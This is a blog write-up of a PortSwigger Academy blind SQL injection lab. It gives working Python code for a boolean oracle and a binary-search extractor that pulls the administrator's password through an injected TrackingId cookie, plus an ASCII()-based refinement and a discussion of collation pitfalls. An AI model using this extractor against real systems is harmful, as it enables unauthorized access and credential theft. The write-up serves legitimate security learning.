---
title: 'Blind SQL injection: a binary-search extractor in Python'
description: 'A blind SQL injection returns no visible data. The boolean oracle, binary-search extraction in Python, and the robustness flaw hidden in my own script.'
date: 2026-12-15
tags: [security, sql-injection, python]
---

## The injection that shows nothing

The lab comes from the PortSwigger Web Security Academy: a legal training environment built for this. The application sets a `TrackingId` cookie. That cookie goes into a server-side SQL query. The page never returns the result of that query. It only shows one message, `Welcome back!`, when the query succeeds.

This is a blind SQL injection. I have no data on screen. I have a binary signal: the message is there, or it is not. The whole game is turning that signal into an extraction channel.

## Setting up the oracle before hunting

An oracle, here, is a closed question I ask the database through the injection. The answer comes back as the presence or absence of the message.

Before extracting anything, I check that the oracle answers correctly both ways.

```python
def check(condition):
    payload = f"{TRACKING_ID}' AND ({condition})--"
    response = session.get(URL, cookies={"TrackingId": payload}, timeout=15)
    response.raise_for_status()
    return "Welcome back!" in response.text
```

```python
if not check("1=1") or check("1=2"):
    raise RuntimeError("Invalid oracle: check the URL and the TrackingId.")
```

`1=1` must return true. `1=2` must return false. If both return the same thing, my oracle is broken and every character extracted afterwards would be wrong. This check rules out the silent false negative: a query that returns zero rows answers “false” whatever the character’s real value.

## Extracting by binary search

I’m after the `administrator` user’s password, character by character. For each position, a binary search over the sorted alphabet.

```python
def find_character(position):
    low, high = 0, len(CHARSET) - 1
    while low < high:
        mid = (low + high) // 2
        char = CHARSET[mid]
        condition = (
            f"SUBSTRING((SELECT password FROM users "
            f"WHERE username='{USERNAME}'),{position},1) > '{char}'"
        )
        if check(condition):
            low = mid + 1
        else:
            high = mid
    char = CHARSET[low]
    condition = (
        f"SUBSTRING((SELECT password FROM users "
        f"WHERE username='{USERNAME}'),{position},1) = '{char}'"
    )
    return char if check(condition) else "?"
```

`SUBSTRING(..., position, 1)` isolates one character. The binary search locates it in the alphabet with `>` comparisons. A final `=` confirmation closes the position.

The gain is arithmetic. My alphabet has 36 symbols: lowercase letters and digits. A naive search tests each symbol, up to 36 requests per character and 720 for a 20-character password. Binary search needs ⌈log₂(36)⌉ = 6 at worst, plus one confirmation. Under 7 per character, around 140 in total. I had first run a cluster bomb in Burp Intruder Community, rate-limited and slow enough to justify the script.

The password length, 20, I found beforehand, also by binary search on `LENGTH(...) > n`. It is hard-coded in the script to keep it readable.

## The flaw my own script contains

A security engineer reading this code should spot a problem. I’m comparing strings: `... > 'f'`. That assumes the database sorts its characters the way Python sorts mine. The assumption is fragile.

Python sorts by Unicode code point. A database sorts according to its collation. With a binary collation, the two orders coincide. With a case-insensitive linguistic collation, they diverge, and `'F' = 'f'` can become true. On a password or a hash, a single wrong character makes the extraction useless.

The `=` confirmation net doesn’t always save me. It can return true by coincidence under a case-insensitive collation, and let a wrong character through.

On this particular lab, the alphabet is limited to lowercase and digits, so the problem never fires. I flag it anyway. The script as written would lie on a real database.

## The robust version: compare numbers

The fix is to compare numeric codes rather than letters.

```python
condition = (
    f"ASCII(SUBSTRING((SELECT password FROM users "
    f"WHERE username='{USERNAME}'),{position},1)) > {mid_code}"
)
```

`ASCII()` returns the character’s code. The binary search then runs over an integer. The order becomes unambiguous and the collation can no longer betray it. This is, in simplified form, what sqlmap does under the hood.

The function depends on the DBMS: `ASCII()` on MySQL, PostgreSQL, Oracle and MS SQL; `ORD()` or `UNICODE()` for wide Unicode. Same logic as for the version function: the technique is stable, the syntax follows the engine.

## What I take from it

The four variants of blind SQLi share a single extraction engine, binary search, with an interchangeable sensor: the oracle. Here the sensor reads a message in the page. Elsewhere it reads a SQL error, a response delay, an outbound network request. The rest of the script doesn’t move.

The full code lives in my learning journal: [AppSec journal](/en/lab/journal-appsec/).
